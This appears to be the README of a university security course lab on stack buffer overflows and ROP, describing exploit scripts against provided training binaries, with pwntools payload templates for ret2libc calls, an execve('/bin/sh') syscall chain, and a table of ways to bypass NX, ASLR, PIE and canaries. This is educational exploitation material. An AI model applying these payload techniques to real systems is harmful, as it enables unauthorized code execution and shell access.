# 实验 2A：栈溢出与 ROP 利用

中国科学院大学《软件与系统安全》课程实验 2A

## 目录结构

```
experiment2A/
├── AGENTS.md               # 项目说明（给 AI 助手的指引）
├── README.md               # 本文件
├── Dockerfile              # Docker 环境配置
├── run.sh                  # Docker 便捷脚本
├── binaries/               # 实验二进制文件（6 个 i386 ELF）
├── src/                    # exploit 脚本
│   ├── exp_ret2text*.py
│   ├── exp_ret2shellcode*.py
│   ├── exp_ret2syscall*.py
│   ├── exp_ret2libc1*.py
│   ├── exp_ret2libc2*.py
│   ├── exp_ret2libc3*.py
│   └── exp_ret2csu.py      # 扩展题（64-bit）
├── evidence/               # 实验日志和截图
├── docs/                   # 实验文档
│   ├── experiment2A.md     # 实验要求
│   ├── report.md           # 实验报告草稿
│   └── static_analysis.md  # 静态分析结果
├── analyze_all.py          # 一键分析脚本
├── gdb_offset.py           # GDB 偏移分析
├── auto_offset.py          # 自动偏移检测
└── find_offsets.sh         # 偏移查找脚本
```

## 快速开始

### 1. 构建 Docker 环境

```bash
cd experiment2A
export PATH="$HOME/.docker/bin:$PATH"  # macOS 需要
docker build --platform linux/amd64 -t sss-lab2a .
```

### 2. 一键分析所有二进制

```bash
docker run --rm -v $(pwd):/pwn sss-lab2a python3 /pwn/analyze_all.py
```

输出保存在 `evidence/analysis_results.txt`

### 3. 运行单个 exploit

```bash
# 进入交互 shell
docker run --rm -it -v $(pwd):/pwn sss-lab2a bash

# 在容器内
cd /pwn/src
python3 exp_ret2text_v2.py
```

### 4. 调试模式

```bash
docker run --rm -it -v $(pwd):/pwn sss-lab2a bash

# 在容器内用 GDB 调试
python3 exp_ret2text_v2.py --debug
```

## 实验任务清单

### 基础任务（4-5 个）

- [ ] ret2text：控制流劫持到已有代码
- [ ] ret2shellcode：注入并执行 shellcode
- [ ] ret2syscall：ROP 链构造系统调用
- [ ] ret2libc1：调用 PLT 中的 system
- [ ] ret2libc2：两次 ROP 调用（gets + system）
- [ ] ret2libc3：GOT 泄漏绕过 ASLR

### 扩展任务

- [ ] ret2csu：64 位高级 ROP（HITCON Training level5）

### 其他任务

- [ ] 实验报告（report.md → report.pdf）
- [ ] 实验演示视频（play.mp4）
- [ ] Git 仓库提交历史

## 实验环境

- **宿主机**：macOS（Apple Silicon arm64）
- **容器**：Ubuntu 20.04 x86_64（Docker with platform linux/amd64）
- **工具链**：
  - Python 3.8 + pwntools 4.15+
  - GDB + pwndbg（或 peda）
  - file, checksec, objdump, readelf
  - ROPgadget（可选）

## 关键知识点

### 1. 32 位调用约定（cdecl）

```
栈布局（从低到高地址）：
  [buffer]        ← gets() 写入区域
  [padding]       ← 填充到 EBP
  [saved EBP]     ← 4 字节
  [return addr]   ← 4 字节（我们要覆盖的）
  [arg1]          ← 被调用函数的第一个参数
  [arg2]
  ...
```

### 2. ROP 链示例

**ret2libc1**：
```python
payload = flat(
    b'A' * offset,
    system_plt,       # 返回地址
    0xdeadbeef,       # system 的返回地址（无关紧要）
    binsh_addr        # system 的参数
)
```

**ret2libc2** (两次调用):
```python
payload = flat(
    b'A' * offset,
    gets_plt,
    system_plt,       # gets 返回后跳到这里
    buf2_addr,        # gets 的参数
    0xdeadbeef,       # system 的返回地址
    buf2_addr         # system 的参数
)
```

**ret2syscall** (execve):
```python
payload = flat(
    b'A' * offset,
    pop_eax,          # pop eax; ret
    11,               # eax = 11 (execve)
    pop_edx_ecx_ebx,  # pop edx; pop ecx; pop ebx; ret
    0,                # edx = 0
    0,                # ecx = 0
    binsh_addr,       # ebx = "/bin/sh"
    int_0x80          # int 0x80
)
```

### 3. 保护机制

| 保护 | 说明 | 绕过方法 |
|------|------|----------|
| NX | 栈不可执行 | ROP（复用已有代码） |
| ASLR | 地址随机化 | 信息泄漏（GOT 泄漏） |
| PIE | 代码段随机化 | 信息泄漏 + 偏移计算 |
| Canary | 栈金丝雀 | 泄漏 canary 或跳过 canary 检查 |
| RELRO | GOT 只读 | Partial RELRO 允许修改 GOT |

## 常见问题

### Q: macOS 能直接运行 i386 ELF 吗？
A: 不能。Apple Silicon 是 arm64 架构，不支持 x86 指令。即使是 Intel Mac，macOS 也不支持 Linux ELF 格式。必须用 Docker 或虚拟机。

### Q: Docker 镜像构建很慢？
A: Ubuntu 官方源在国内较慢，已配置国内 Docker 镜像加速。如果仍然慢，可以尝试切换到阿里云或清华大学镜像源。

### Q: 偏移量怎么确定？
A: 用 GDB + cyclic pattern：
```bash
python3 -c "from pwn import *; print(cyclic(200))" | ./binary
# 在 GDB 中查看 EIP 的值
# 用 cyclic_find(eip_value) 计算偏移
```

### Q: ret2syscall 的 section header 损坏？
A: 使用 ROPgadget 时加上 `--no-sec` 选项，或从 CTF-Wiki 仓库重新下载。

## 参考资料

- [CTF-Wiki ROP 专题](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/)
- [pwntools 文档](https://docs.pwntools.com/)
- 课程课件：P36-P77（栈溢出与 ROP）
- Nightmare（pwn 教程）
- 红队笔记

## 提交要求

截止时间：2026 年 12 月 10 日 23:55

提交格式：
```
姓名_学号_EX2A/
├── 姓名_学号_ex2A_src/
│   └── 实验相关源码
├── 姓名_学号_ex2A_play.mp4
└── 姓名_学号_ex2A_report.pdf
```

实验报告必须包含 Git 仓库链接。
